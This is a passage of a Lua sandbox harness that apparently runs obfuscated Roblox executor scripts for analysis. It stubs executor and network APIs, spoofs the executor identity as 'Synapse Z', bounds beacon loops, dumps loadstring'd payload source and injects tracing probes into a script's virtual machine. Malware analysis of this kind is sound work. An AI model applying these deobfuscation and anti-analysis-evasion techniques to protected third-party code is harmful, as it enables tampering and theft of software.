
-- v14.7 generic runner: S0-native env + __index auto-stub layer (probe)
-- S0 = the script's own environment table: writable, getfenv(0/1) == S0,
-- loadstring'd chunks inherit it, and pairs(S0) shows no stub keys.
local REALG = _G
local S0 = getfenv(1)
local realtype = REALG.type
local safeprint = REALG.print
local safetostring = REALG.tostring
local safepcall = REALG.pcall
local saferawset = REALG.rawset
local REPORT = { globals = {}, calls = {} }
local RETURN_RESULTS = true
local PROBE_N = 0
local TRACE_VM = true
local FINAL_PARTS = {}
local function note_global(k)
  local c = (REPORT.globals[k] or 0) + 1
  REPORT.globals[k] = c
  if c == 1 then
    safeprint("[runner] global: " .. k)
  end
end
local function note_call(k)
  local c = (REPORT.calls[k] or 0) + 1
  REPORT.calls[k] = c
  if c <= 5 or c % 2000 == 0 then
    safeprint("[runner] call: " .. k .. " #" .. c)
  end
end
local function is_stub(v)
  return realtype(v) == "table" and rawget(v, "__stubname") ~= nil
end
local BEHAVIOR = {}
local FIELDS = {}
local function stub_for(name)
  local t
  t = setmetatable({ __stubname = name }, {
    __index = function(tt, k)
      local fv = FIELDS[name .. "." .. tostring(k)]
      if fv ~= nil then
        return fv
      end
      local path = name .. "." .. tostring(k)
      local c = (REPORT.calls[path] or 0) + 1
      REPORT.calls[path] = c
      if c == 1 and #path < 120 then
        safeprint("[runner] field: " .. path)
      end
      return stub_for(name .. "." .. tostring(k))
    end,
    __newindex = function(tt, k, v)
      rawset(tt, k, v)
    end,
    __call = function(tt, ...)
      note_call(name)
      local b = BEHAVIOR[name]
      if not b then
        for k2, v2 in pairs(BEHAVIOR) do
          local n2, nm = #k2, #name
          if nm > n2 and string.sub(name, nm - n2 + 1) == k2 then
            b = v2
            break
          end
        end
      end
      if b then
        return b(...)
      end
      return stub_for(name .. "()")
    end,
    __tostring = function()
      return "<stub " .. name .. ">"
    end,
  })
  return t
end
local YIELD_BUDGET = 16
local function run_now(f, ...)
  if type(f) ~= "function" then
    return nil
  end
  local ok, e = pcall(f, ...)
  if not ok then
    safeprint("[runner] spawn-error: " .. tostring(e))
  end
  return nil
end
-- BUGFIX (engine round): spawn/task.spawn used to run the function INLINE.
-- Any sample with an infinite `while true ... task.wait()` beacon (very common
-- as a presence/heartbeat prelude) would spin forever (wait returns 0) and
-- hang the entire run before the obfuscated payload ever starts.
-- task.defer was mapped to BEHAVIOR["wait"], so deferred callbacks were
-- silently DROPPED (never executed at all).
-- Fix: enqueue spawns; drain the queue after the main chunk returns; give
-- every drain a small wait-yield budget so infinite beacon loops terminate
-- cleanly with a [runner] spawn-error instead of hanging the process.
local SPAWNQ = {}
local function run_later(f, ...)
  if type(f) ~= "function" then
    return nil
  end
  SPAWNQ[#SPAWNQ + 1] = { f, table.pack(...) }
  return nil
end
local function db_probe(self, buf, enum)
  PROBE_N = PROBE_N + 1
  if realtype(buf) ~= "userdata" and realtype(buf) ~= "buffer" and not is_stub(buf) then
    self, buf = nil, self
  end
  local s2 = buffer.tostring(buf)
  safeprint("\1@PROBE_DECOMPRESS_BUFFER@\1" .. PROBE_N .. "@" .. #s2 .. "@\1" .. s2)
  return buffer.create(0)
end
local function db_final(self, buf, enum)
  PROBE_N = PROBE_N + 1
  if realtype(buf) ~= "userdata" and realtype(buf) ~= "buffer" and not is_stub(buf) then
    self, buf = nil, self
  end
  local part = FINAL_PARTS[PROBE_N]
  if part == nil then
    safeprint("[runner] WARNING: no embedded part for DecompressBuffer call " .. PROBE_N)
    return buffer.create(0)
  end
  return buffer.fromstring(part)
end
BEHAVIOR["game.HttpGet"] = function(self, u, c)
  return ""
end
BEHAVIOR["game.HttpGetAsync"] = BEHAVIOR["game.HttpGet"]
BEHAVIOR["game.httpGet"] = BEHAVIOR["game.HttpGet"]
BEHAVIOR["game.GetService"] = function(self, svc)
  if is_stub(svc) then
    return stub_for(rawget(svc, "__stubname"))
  end
  return stub_for("game." .. tostring(svc))
end
BEHAVIOR["wait"] = function(t)
  YIELD_BUDGET = YIELD_BUDGET - 1
  if YIELD_BUDGET < 0 then
    error("[runner] wait budget exhausted (infinite wait loop)", 0)
  end
  return 0
end
BEHAVIOR["task.wait"] = BEHAVIOR["wait"]
BEHAVIOR["task.defer"] = function(f, ...)
  return run_later(f, ...)
end
BEHAVIOR["spawn"] = function(f, ...)
  return run_later(f, ...)
end
BEHAVIOR["task.spawn"] = BEHAVIOR["spawn"]
BEHAVIOR["delay"] = function(t, f)
  return run_later(f)
end
BEHAVIOR["task.delay"] = BEHAVIOR["delay"]
BEHAVIOR["Instance.new"] = function(cls, parent)
  return stub_for("Instance." .. tostring(cls))
end
BEHAVIOR["Drawing.new"] = function(kind)
  return stub_for("Drawing." .. tostring(kind))
end
BEHAVIOR["warn"] = function(...)
  safeprint("[warn]", ...)
  return nil
end
BEHAVIOR["typeof"] = function(v)
  if is_stub(v) then
    return "userdata"
  end
  return type(v)
end
local function vec3(x, y, z)
  x, y, z = x or 0, y or 0, z or 0
  local m = math.sqrt(x * x + y * y + z * z)
  return setmetatable({ X = x, Y = y, Z = z, Magnitude = m }, {
    __add = function(a, b) return vec3(a.X + b.X, a.Y + b.Y, a.Z + b.Z) end,
    __sub = function(a, b) return vec3(a.X - b.X, a.Y - b.Y, a.Z - b.Z) end,
    __mul = function(a, b)
      if realtype(b) == "number" then return vec3(a.X * b, a.Y * b, a.Z * b) end
      if realtype(a) == "number" then return vec3(b.X * a, b.Y * a, b.Z * a) end
      return vec3(a.X * b.X, a.Y * b.Y, a.Z * b.Z)
    end,
    __div = function(a, b)
      if realtype(b) == "number" then return vec3(a.X / b, a.Y / b, a.Z / b) end
      return vec3(a.X / b.X, a.Y / b.Y, a.Z / b.Z)
    end,
    __unm = function(a) return vec3(-a.X, -a.Y, -a.Z) end,
    __eq = function(a, b) return a.X == b.X and a.Y == b.Y and a.Z == b.Z end,
    __tostring = function(a) return a.X .. ", " .. a.Y .. ", " .. a.Z end,
    __index = function(v, k)
      if k == "Unit" then
        local mm = v.Magnitude
        if mm > 0 then
          return vec3(v.X / mm, v.Y / mm, v.Z / mm)
        end
        return vec3(0, 0, 0)
      end
      if k == "Dot" then return function(o) return v.X * o.X + v.Y * o.Y + v.Z * o.Z end end
      if k == "Cross" then return function(o) return vec3(v.Y * o.Z - v.Z * o.Y, v.Z * o.X - v.X * o.Z, v.X * o.Y - v.Y * o.X) end end
      if k == "Lerp" then return function(o, a) return vec3(v.X + (o.X - v.X) * a, v.Y + (o.Y - v.Y) * a, v.Z + (o.Z - v.Z) * a) end end
      return nil
    end,
  })
end
BEHAVIOR["Vector3.new"] = function(x, y, z) return vec3(x, y, z) end
BEHAVIOR["Vector3.zero"] = nil
FIELDS["Vector3.zero"] = vec3(0, 0, 0)
FIELDS["Vector3.one"] = vec3(1, 1, 1)
FIELDS["Vector3.xAxis"] = vec3(1, 0, 0)
FIELDS["Vector3.yAxis"] = vec3(0, 1, 0)
FIELDS["Vector3.zAxis"] = vec3(0, 0, 1)
local function vec2(x, y)
  x, y = x or 0, y or 0
  return setmetatable({ X = x, Y = y, Magnitude = math.sqrt(x * x + y * y) }, {
    __add = function(a, b) return vec2(a.X + b.X, a.Y + b.Y) end,
    __sub = function(a, b) return vec2(a.X - b.X, a.Y - b.Y) end,
    __mul = function(a, b)
      if realtype(b) == "number" then return vec2(a.X * b, a.Y * b) end
      if realtype(a) == "number" then return vec2(b.X * a, b.Y * a) end
      return vec2(a.X * b.X, a.Y * b.Y)
    end,
    __div = function(a, b)
      if realtype(b) == "number" then return vec2(a.X / b, a.Y / b) end
      return vec2(a.X / b.X, a.Y / b.Y)
    end,
    __unm = function(a) return vec2(-a.X, -a.Y) end,
    __tostring = function(a) return a.X .. ", " .. a.Y end,
    __index = function(v, k)
      if k == "Unit" then
        local mm = v.Magnitude
        if mm > 0 then
          return vec2(v.X / mm, v.Y / mm)
        end
        return vec2(0, 0)
      end
      if k == "Dot" then return function(o) return v.X * o.X + v.Y * o.Y end end
      if k == "Lerp" then return function(o, a) return vec2(v.X + (o.X - v.X) * a, v.Y + (o.Y - v.Y) * a) end end
      return nil
    end,
  })
end
BEHAVIOR["Vector2.new"] = function(x, y) return vec2(x, y) end
FIELDS["Vector2.zero"] = vec2(0, 0)
FIELDS["Vector2.one"] = vec2(1, 1)
local function udim(sc, of)
  return setmetatable({ Scale = sc or 0, Offset = of or 0 }, {
    __add = function(a, b) return udim(a.Scale + b.Scale, a.Offset + b.Offset) end,
    __tostring = function(a) return tostring(a.Scale) .. ", " .. tostring(a.Offset) end,
  })
end
BEHAVIOR["UDim.new"] = function(sc, of)
  return udim(sc, of)
end
BEHAVIOR["UDim2.new"] = function(xs, xo, ys, yo)
  return setmetatable({ X = { Scale = xs or 0, Offset = xo or 0 }, Y = { Scale = ys or 0, Offset = yo or 0 } }, {
    __tostring = function(a) return "{" .. tostring(a.X.Scale) .. ", " .. tostring(a.X.Offset) .. "}, {" .. tostring(a.Y.Scale) .. ", " .. tostring(a.Y.Offset) .. "}" end,
    __index = function(v, k)
      if k == "Width" then return v.X end
      if k == "Height" then return v.Y end
      return nil
    end,
  })
end
BEHAVIOR["Color3.new"] = function(r, g, b)
  return setmetatable({ R = r or 0, G = g or 0, B = b or 0 }, {
    __tostring = function(a) return tostring(a.R) .. ", " .. tostring(a.G) .. ", " .. tostring(a.B) end,
  })
end
BEHAVIOR["Color3.fromRGB"] = BEHAVIOR["Color3.new"]
BEHAVIOR["Color3.fromHSV"] = function(h, s2, v2)
  return setmetatable({ R = v2 or 0, G = v2 or 0, B = v2 or 0 }, {})
end
BEHAVIOR["Random.new"] = function(seed)
  local s3 = seed or os.time() % 100000
  return setmetatable({}, {
    __index = function(v, k)
      if k == "NextInteger" then return function(mn, mx) return math.random(mn or 0, mx or 1) end end
      if k == "NextNumber" then return function(mn, mx) return math.random() * ((mx or 1) - (mn or 0)) + (mn or 0) end end
      if k == "NextUnitVector" then return function() return vec3(math.random() - 0.5, math.random() - 0.5, math.random() - 0.5) end end
      if k == "Clone" then return function() return BEHAVIOR["Random.new"](s3) end end
      return nil
    end,
  })
end
BEHAVIOR["identifyexecutor"] = function()
  return "Synapse Z"
end
BEHAVIOR["identify_executors"] = function()
  return { "Synapse Z" }
end
BEHAVIOR["getexecutorname"] = BEHAVIOR["identifyexecutor"]
BEHAVIOR["iscclosure"] = function(f)
  return true
end
BEHAVIOR["islclosure"] = function(f)
  return true
end
BEHAVIOR["isclosure"] = BEHAVIOR["iscclosure"]
BEHAVIOR["is_l_closure"] = BEHAVIOR["islclosure"]
BEHAVIOR["checkcaller"] = function()
  return true
end
BEHAVIOR["newcclosure"] = function(f)
  return f
end
BEHAVIOR["hookfunction"] = function(old, new2)
  return old
end
BEHAVIOR["hookmetamethod"] = function(obj, mm, fn)
  return fn
end
BEHAVIOR["getgenv"] = function()
  return S0
end
BEHAVIOR["getrawmetatable"] = function(v)
  return getmetatable(v)
end
BEHAVIOR["setreadonly"] = function(t, r)
  return nil
end
BEHAVIOR["getconnections"] = function(...)
  return {}
end
BEHAVIOR["request"] = function(opts)
  return { Success = true, StatusCode = 200, Body = "" }
end
BEHAVIOR["http_request"] = BEHAVIOR["request"]
BEHAVIOR["writefile"] = function(p2, c2)
  return nil
end
BEHAVIOR["readfile"] = function(p2)
  return ""
end
BEHAVIOR["isfile"] = function(p2)
  return false
end
BEHAVIOR["isfolder"] = function(p2)
  return false
end
BEHAVIOR["makefolder"] = function(p2)
  return nil
end
BEHAVIOR["setclipboard"] = function(c2)
  return nil
end
BEHAVIOR["queue_on_teleport"] = function(c2)
  return nil
end
BEHAVIOR["decompile"] = function(f)
  return "return nil"
end
BEHAVIOR["compile"] = function(src, name)
  if type(src) ~= "string" then
    return nil, "expected string source"
  end
  local f, e = REALG.loadstring(src, name)
  return f, e
end
BEHAVIOR["getcallingscript"] = function()
  return stub_for("Script")
end
-- UNC / sUNC executor API surface
BEHAVIOR["restorefunction"] = function(f)
  return f
end
BEHAVIOR["restore_callback"] = BEHAVIOR["restorefunction"]
BEHAVIOR["hookmetatable"] = function(mt, hooks)
  return mt
end
BEHAVIOR["unhookmetatable"] = function(mt)
  return mt
end
BEHAVIOR["hooksignal"] = function(sig, fn)
  return fn
end
BEHAVIOR["signalconnection"] = function()
  return nil
end
BEHAVIOR["isnetworkowner"] = function()
  return true
end
BEHAVIOR["setfpscap"] = function(n)
  return nil
end
BEHAVIOR["getfpscap"] = function()
  return 60
end
BEHAVIOR["setthreadidentity"] = function(n)
  return nil
end
BEHAVIOR["getthreadidentity"] = function()
  return 8
end
BEHAVIOR["rconsoleprint"] = function(...)
  safeprint(...)
end
BEHAVIOR["rconsolewarn"] = function(...)
  safeprint(...)
end
BEHAVIOR["rconsoleerr"] = function(...)
  safeprint(...)
end
BEHAVIOR["rconsoleinfo"] = function(...)
  safeprint(...)
end
BEHAVIOR["rconsoleclear"] = function() end
BEHAVIOR["rconsolename"] = function() end
BEHAVIOR["consolecreate"] = function() end
BEHAVIOR["messagebox"] = function(...)
  return nil
end
BEHAVIOR["getprinthelpers"] = function()
  return {}
end
BEHAVIOR["getcurrentthread"] = function()
  return coroutine.running()
end
BEHAVIOR["setsimulationradius"] = function()
  return nil
end
BEHAVIOR["setrenderproperty"] = function()
  return nil
end
BEHAVIOR["getrenderproperty"] = function()
  return nil
end
BEHAVIOR["getassets"] = function()
  return {}
end
BEHAVIOR["getreg"] = function()
  return {}
end
BEHAVIOR["getregistry"] = BEHAVIOR["getreg"]
BEHAVIOR["getgc"] = function()
  return {}
end
BEHAVIOR["getgc(false)"] = BEHAVIOR["getgc"]
BEHAVIOR["getinstances"] = function()
  return {}
end
BEHAVIOR["getloadedmodules"] = function()
  return {}
end
BEHAVIOR["getfuncname"] = function(f)
  return "f"
end
BEHAVIOR["is_websocket"] = function(v)
  return false
end
BEHAVIOR["isfunction"] = function(f)
  return type(f) == "function"
end
BEHAVIOR["islambda"] = BEHAVIOR["isfunction"]
BEHAVIOR["isexecutorclosure"] = function(f)
  return true
end
BEHAVIOR["getfunctionbytecode"] = function(f)
  return ""
end
BEHAVIOR["getconstant"] = function(f, i)
  return nil
end
BEHAVIOR["getconstants"] = function(f)
  return {}
end
BEHAVIOR["setconstant"] = function(f, i, v)
  return nil
end
BEHAVIOR["getupvalue"] = function(f, i)
  return nil
end
BEHAVIOR["getupvalues"] = function(f)
  return {}
end
BEHAVIOR["setupvalue"] = function(f, i, v)
  return nil
end
BEHAVIOR["getglobals"] = function(f)
  return {}
end
BEHAVIOR["setglobal"] = function(f, k, v)
  return nil
end
BEHAVIOR["getcallbacks"] = function()
  return {}
end
BEHAVIOR["getcallbackvalue"] = function(o, k)
  return nil
end
BEHAVIOR["firesignal"] = function(sig, ...)
  return nil
end
BEHAVIOR["fireclickdetector"] = function(d, d2)
  return nil
end
BEHAVIOR["firetouchinterest"] = function(a, b, t)
  return nil
end
BEHAVIOR["fireproximityprompt"] = function(p)
  return nil
end
BEHAVIOR["fireinput"] = function(...)
  return nil
end
BEHAVIOR["appendfile"] = function(p2, c2)
  return nil
end
BEHAVIOR["delfile"] = function(p2)
  return nil
end
BEHAVIOR["delfolder"] = function(p2)
  return nil
end
BEHAVIOR["listfiles"] = function(p2)
  return {}
end
BEHAVIOR["loadfile"] = function(p2)
  return nil
end
BEHAVIOR["getrenv"] = function()
  return S0
end
BEHAVIOR["getenv"] = function(f)
  return S0
end
BEHAVIOR["getsenv"] = function(s2)
  return S0
end
BEHAVIOR["getrunningscripts"] = function()
  return {}
end
BEHAVIOR["setrbxclipboard"] = BEHAVIOR["setclipboard"]
BEHAVIOR["getsynctime"] = function()
  return 0
end
BEHAVIOR["getsynapsezone"] = function()
  return 0
end
BEHAVIOR["executorname"] = BEHAVIOR["identifyexecutor"]
BEHAVIOR["checkmessage"] = function()
  return nil
end
BEHAVIOR["tick"] = function()
  return os.clock()
end
BEHAVIOR["time"] = function()
  return os.time()
end
FIELDS["Vector3.new"] = function(x, y, z)
  return vec3(x, y, z)
end
FIELDS["Vector2.new"] = function(x, y)
  return vec2(x, y)
end
FIELDS["UDim.new"] = function(sc, of)
  return udim(sc, of)
end
FIELDS["UDim2.new"] = function(xs, xo, ys, yo)
  return BEHAVIOR["UDim2.new"](xs, xo, ys, yo)
end
FIELDS["Color3.new"] = function(r, g, b)
  return BEHAVIOR["Color3.new"](r, g, b)
end
FIELDS["Color3.fromRGB"] = BEHAVIOR["Color3.fromRGB"]
FIELDS["Color3.fromHSV"] = BEHAVIOR["Color3.fromHSV"]
FIELDS["Random.new"] = function(seed)
  return BEHAVIOR["Random.new"](seed)
end
FIELDS["Instance.new"] = function(cls, parent)
  return stub_for("Instance." .. tostring(cls))
end
FIELDS["Drawing.new"] = function(kind)
  return stub_for("Drawing." .. tostring(kind))
end
FIELDS["Path2DControlPoint.new"] = function(...)
  return stub_for("Path2DControlPoint()")
end
FIELDS["CFrame.new"] = function(...)
  return stub_for("CFrame()")
end
FIELDS["CFrame.identity"] = stub_for("CFrame()")
FIELDS["CFrame.lookAt"] = function(...)
  return stub_for("CFrame()")
end
FIELDS["CFrame.Angles"] = function(...)
  return stub_for("CFrame()")
end
FIELDS["task.spawn"] = function(f, ...)
  return run_later(f, ...)
end
FIELDS["task.defer"] = function(f, ...)
  return run_later(f, ...)
end
FIELDS["task.delay"] = function(t, f)
  return run_later(f)
end
FIELDS["task.wait"] = BEHAVIOR["wait"]
FIELDS["task.cancel"] = function(t)
  return nil
end
FIELDS["wait"] = BEHAVIOR["wait"]
FIELDS["spawn"] = function(f, ...)
  return run_later(f, ...)
end
FIELDS["delay"] = function(t, f)
  return run_later(f)
end
FIELDS["warn"] = function(...)
  safeprint("[warn]", ...)
  return nil
end
FIELDS["typeof"] = function(v)
  if is_stub(v) then
    return "userdata"
  end
  return realtype(v)
end
FIELDS["game.GetService"] = function(self, svc)
  return BEHAVIOR["game.GetService"](self, svc)
end
FIELDS["game.HttpGet"] = function(self, u, c)
  return ""
end
FIELDS["game.HttpGetAsync"] = FIELDS["game.HttpGet"]
FIELDS["game.IsLoaded"] = function(self)
  return true
end
FIELDS["game.Load"] = function(self, u)
  return ""
end
FIELDS["game.Players.LocalPlayer.Name"] = "Runner"
FIELDS["game.Players.LocalPlayer.UserId"] = 1234567
FIELDS["game.Players.LocalPlayer.DisplayName"] = "runner"
FIELDS["game.Players.LocalPlayer.AccountAge"] = 365
FIELDS["game.PlaceId"] = 4567890123
FIELDS["game.GameId"] = 987654321
FIELDS["game.JobId"] = "00000000-0000-0000-0000-000000000000"
FIELDS["game.CreatorId"] = 1
FIELDS["game.CreatorType"] = "User"
BEHAVIOR[".DecompressBuffer"] = db_probe
local log_loads = {}
local vm_counts = {}
local VM_TRACE_DEPTH = 400
VM_TOTAL = 0
local function vm_total_tick()
  VM_TOTAL = VM_TOTAL + 1
  if VM_TOTAL % 1000000 == 0 then
    local hot = {}
    for k2, v2 in pairs(vm_counts) do
      hot[#hot + 1] = {k2, v2}
    end
    table.sort(hot, function(a, b)
      return a[2] > b[2]
    end)
    local acc = ""
    for i2 = 1, math.min(6, #hot) do
      acc = acc .. hot[i2][1] .. "=" .. hot[i2][2] .. " "
    end
    safeprint("[vm] TOTAL #" .. VM_TOTAL .. " t=" .. string.format("%.1f", os.clock()) .. " HOT: " .. acc)
  end
end
local function vm_traced(mname, fn)
  return function(self, ...)
    local c = (vm_counts[mname] or 0) + 1
    vm_counts[mname] = c
    VM_TOTAL = VM_TOTAL + 1
    if c <= VM_TRACE_DEPTH or c % 500000 == 0 then
      local a1, a2 = ...
      local extra = ""
      if realtype(a2) == "table" and realtype(a2[13]) == "number" then
        extra = " pos13=" .. string.format("%.0f", a2[13])
      end
      safeprint("[vm] " .. mname .. " #" .. c .. " t=" .. string.format("%.1f", os.clock()) .. " args=" .. realtype(a1) .. "," .. realtype(a2) .. extra .. " total=" .. VM_TOTAL)
    end
    if mname == "p" and c % 50000 == 0 then
      local a1, a2, a3 = ...
      local selfdesc = "?"
      if realtype(self) == "table" then
        local n2 = REALG.rawlen and REALG.rawlen(self) or -1
        local acc = ""
        for i2 = 1, math.min(n2, 24) do
          local vv = self[i2]
          local vs
          if realtype(vv) == "string" then
            vs = "s:" .. string.sub(vv, 1, 12)
          elseif realtype(vv) == "function" then
            vs = "FN"
          elseif realtype(vv) == "table" then
            local deep = "{"
            for i3 = 1, 8 do
              local w2 = vv[i3]
              deep = deep .. (realtype(w2) == "string" and ("s:" .. string.sub(w2, 1, 8)) or (realtype(w2) .. ":" .. tostring(w2))) .. ","
            end
            vs = "T" .. (REALG.rawlen and REALG.rawlen(vv) or -1) .. deep .. "}"
          else
            vs = realtype(vv) .. ":" .. tostring(vv)
          end
          acc = acc .. i2 .. "=" .. vs .. " "
        end
        selfdesc = "len" .. tostring(n2) .. " [" .. acc .. "]"
      end
      safeprint("[pval] #" .. c .. " self=" .. selfdesc .. " i=" .. tostring(a1) .. " j=" .. tostring(a2) .. " k=" .. tostring(a3))
    end
    vm_total_tick()
    if VM_TOTAL % 20000000 == 0 then
      safeprint("[vm] HEARTBEAT total=" .. VM_TOTAL .. " t=" .. string.format("%.1f", os.clock()))
    end
    local rets = table.pack(fn(self, ...))
    if c <= VM_TRACE_DEPTH then
      safeprint("[vmr] " .. mname .. " #" .. c .. " -> " .. realtype(rets[1]) .. "," .. realtype(rets[2]) .. (realtype(rets[1]) == "number" and ("=" .. tostring(rets[1])) or "") .. (realtype(rets[3]) == "number" and (" r3=" .. tostring(rets[3])) or ""))
    end
    return table.unpack(rets, 1, rets.n)
  end
end
local function vm_wrap_table(t)
  if realtype(t) ~= "table" then
    return t
  end
  local wrapkeys = {}
  for k, v in pairs(t) do
    if realtype(v) == "function" then
      wrapkeys[#wrapkeys + 1] = { tostring(k), v }
      rawset(t, k, vm_traced(tostring(k), v))
    end
  end
  table.sort(wrapkeys, function(a, b)
    return a[1] < b[1]
  end)
  safeprint("[runner] wrapped keys (" .. #wrapkeys .. "): " .. (function()
    local acc = ""
    for _, e2 in ipairs(wrapkeys) do
      acc = acc .. e2[1] .. " "
    end
    return acc
  end)())
  for _, e2 in ipairs(wrapkeys) do
    local s2 = debug.info(e2[2], "s")
    local l2 = debug.info(e2[2], "l")
    local n2 = debug.info(e2[2], "n")
    safeprint("[runner] fn " .. e2[1] .. " src=" .. tostring(s2) .. " line=" .. tostring(l2) .. " name=" .. tostring(n2))
  end
  local mt = REALG.getmetatable(t)
  if mt and realtype(mt.__call) == "function" then
    mt.__call = vm_traced("__call", mt.__call)
  end
  return t
end
local function esc_bytes(s3)
  local out = {}
  for i = 1, #s3 do
    local b = string.byte(s3, i)
    if b >= 32 and b < 127 then
      out[i] = string.char(b)
    else
      out[i] = "\\" .. b
    end
  end
  return table.concat(out)
end
local function loadstring_log(src, name)
  local f, e = REALG.loadstring(src, name)
  local n = #log_loads + 1
  log_loads[n] = (type(src) == "string") and src or nil
  safeprint("[runner] loadstring#" .. n .. " type=" .. type(src) .. " len=" .. (type(src) == "string" and #src or -1) .. " name=" .. tostring(name) .. " ok=" .. tostring(f ~= nil))
  if type(src) == "string" and #src > 1000 then
    safeprint("[runner] src#" .. n .. " head: " .. esc_bytes(string.sub(src, 1, 160)))
    safeprint("[runner] src#" .. n .. " tail: " .. esc_bytes(string.sub(src, -240)))
    if TRACE_VM then
      safeprint("\1@LOADSTRING_SRC@\1" .. n .. "@" .. #src .. "@\1" .. src)
      -- BUGFIX (engine round): stdout is block-buffered (stdio, 4KB); the
      -- chunk print leaves its last <4KB in the userspace buffer and a
      -- timeout SIGKILL (process never exits) loses it -> captured chunk is
      -- 1-3KB short of the declared length and fails the byte-exact check.
      -- Printing a >=4KB filler pushes every pending byte through; the
      -- LOADSTRING_END marker lets the extractor detect completeness.
      safeprint(string.rep("=", 4096) .. "\1@LOADSTRING_END@\1" .. n .. "@" .. #src .. "@")
    end
  end
  if not TRACE_VM then
    -- final mode: zero overhead -- return the chunk untouched (no wrapper,
    -- no method wrapping, no deferral; those cost table.pack/unpack per VM
    -- method call and multiply the boot sweep runtime)
    return f, e
  end
  if type(f) == "function" and type(src) == "string" and #src > 1000 then
    local deferred = false
    -- DISABLED for bisect: source modification (stripping the :X() tail) is
    -- suspected of tripping a payload source-integrity check (0e656c33
    -- junk-storms when deferred, ran clean natively in batch 1).
    local vmname = string.match(src, "%}%):(%w+)%(%)?;[%s]*$")
    local chain_call = false
    if not vmname then
      -- second tail shape: }):X()(...);  -- entry called, its result called
      -- with the chunk's varargs (direct-VM family: 0942/2b8e/e816/c12b)
      vmname = string.match(src, "%}%):(%w+)%(%)?%(.-%)%;[%s]*$")
      chain_call = vmname ~= nil
    end
    local s2 = src
    if vmname then
      s2 = string.gsub(src, "%}%):" .. vmname .. "%(%)?%(.-%)%;[%s]*$", "});")
      if not chain_call then
        s2 = string.gsub(src, "%}%):" .. vmname .. "%(%)?;[%s]*$", "});")
      end
      deferred = s2 ~= src
    end
    if deferred then
      safeprint("[runner] vm-entry deferred for tracing (entry=" .. vmname .. ")")
    end
    -- sweep progress probe: inject a per-million-slot print into the boot
    -- sweep's slot loop (3221-style payload: for N=1.0,t,1 do local t,...)
    local s3 = string.gsub(s2, "for N=1%.0,t,1 do local t,a,u,C,B,c;", "for N=1.0,t,1 do if N%%1000000.0==0 then safeprint('[sweep] slot ' .. N .. ' / t=' .. t) end; local t,a,u,C,B,c;")
    if s3 ~= s2 then
      safeprint("[runner] sweep-progress probe injected")
      s2 = s3
    end
    -- PC probe: milestone-print the interpreter's program counter (C) at the
    -- dispatch head; reveals whether the junk region advances (bounded) or
    -- oscillates (punishment loop)
    local s4 = string.gsub(s3 or s2, "repeat local D=U%[C%];", "repeat __pc_probe_ctr=(__pc_probe_ctr or 0)+1;if __pc_probe_ctr==2000000.0 and not __pc_probe_dumped then __pc_probe_dumped=true;local acc='';for j=0,90 do acc=acc..tostring(U[j])..',' end;safeprint('[U] '..acc);local jacc='';for j=1,90 do jacc=jacc..j..':'..tostring(e[j])..'/'..tostring(G[j])..'/'..tostring(l[j])..' ';end;safeprint('[J] '..jacc) end;if __pc_probe_ctr%%2000000.0==0 then local racc='';for j=1,24 do racc=racc..tostring(N[j])..',' end;safeprint('[pcloop] i=' .. __pc_probe_ctr .. ' C=' .. C .. ' H34=' .. tostring(N[155]) .. ' H67=' .. tostring(N[35]) .. ' N=' .. racc) end; local D=U[C];")
    if s4 ~= (s3 or s2) then
      safeprint("[runner] pc probe injected")
      s2 = s4
    end
    local f2 = f
    if deferred then
      f2 = REALG.loadstring(s2, name)
      if type(f2) ~= "function" then
        safeprint("[runner] vm-defer loadstring failed: " .. tostring(f2))
        f2 = f
        deferred = false
      end
    end
    return function(...)
      local r = table.pack(f2(...))
      if realtype(r[1]) == "table" then
        safeprint("[runner] vm-table wrapped")
        vm_wrap_table(r[1])
        if deferred then
          safeprint("[runner] vm running under trace")
          local ok2, e2
          local rvp
          if chain_call then
            rvp = table.pack(pcall(function(...)
              local rv = table.pack(r[1][vmname](r[1]))
              if realtype(rv[1]) == "function" then
                return rv[1](...)
              end
              return table.unpack(rv, 1, rv.n)
            end, ...))
            ok2, e2 = rvp[1], rvp[2]
          else
            rvp = table.pack(pcall(function()
              return r[1][vmname](r[1])
            end))
            ok2, e2 = rvp[1], rvp[2]
          end
          safeprint("[runner] vm finished ok=" .. tostring(ok2) .. " err=" .. tostring(e2))
          local top = {}
          for k2, v2 in pairs(vm_counts) do
            table.insert(top, k2 .. "=" .. v2)
          end
          table.sort(top)
          safeprint("[runner] vm-calls: " .. table.concat(top, " "))
          -- v14.9+: the entry method (e.g. :C()) may RUN the whole VM phase
          -- (bounded) and RETURN the program's next phase (a function) -- the
          -- sample's outer chain (end)()(...); then calls it. Returning nil
          -- here breaks that chain (attempt to call nil). When
          -- RETURN_RESULTS is set, forward the entry call's results instead.
          if RETURN_RESULTS and rvp and rvp[1] then
            return table.unpack(rvp, 2, rvp.n)
          end
          return nil
        end
      end
      return table.unpack(r, 1, r.n)
    end, e
  end
  return f, e
end
local ROBLOX_GLOBALS = {
  game = true, workspace = true, Instance = true, Enum = true,
  Vector2 = true, Vector3 = true, UDim = true, UDim2 = true,
  Color3 = true, CFrame = true, Ray = true, Rect = true,
  NumberRange = true, NumberSequence = true, NumberSequenceKeypoint = true,
  ColorSequence = true, ColorSequenceKeypoint = true, TweenInfo = true,
  BrickColor = true, DateTime = true, Random = true, Region3 = true,
  Faces = true, Axes = true, PhysicalProperties = true, RaycastParams = true,
  OverlapParams = true, Font = true, SharedTable = true,
  task = true, wait = true, spawn = true, delay = true,
  typeof = true, warn = true, tick = true, script = true, shared = true,
  newproxy = true, gcinfo = true, Breaking = true,
  Path2DControlPoint = true,
  identifyexecutor = true, identify_executors = true, getexecutorname = true,
  compile = true,
  iscclosure = true, islclosure = true, isclosure = true, is_l_closure = true,
  checkcaller = true, newcclosure = true, hookfunction = true, hookmetamethod = true,
  getgenv = true, getrawmetatable = true, setreadonly = true, getconnections = true,
  request = true, http_request = true, writefile = true, readfile = true,
  isfile = true, isfolder = true, makefolder = true, setclipboard = true,
  queue_on_teleport = true, decompile = true, getcallingscript = true,
  restorefunction = true, restore_callback = true, getreg = true, getregistry = true,
  getgc = true, getinstances = true, getloadedmodules = true, getfuncname = true,
  is_websocket = true, isfunction = true, islambda = true, isexecutorclosure = true,
  getfunctionbytecode = true, getconstant = true, getconstants = true,
  setconstant = true, getupvalue = true, getupvalues = true, setupvalue = true,
  getglobals = true, setglobal = true, getcallbacks = true, getcallbackvalue = true,
  firesignal = true, fireclickdetector = true, firetouchinterest = true,
  fireproximityprompt = true, fireinput = true, appendfile = true,
  delfile = true, delfolder = true, listfiles = true, loadfile = true,
  getrenv = true, getenv = true, getsenv = true, getrunningscripts = true,
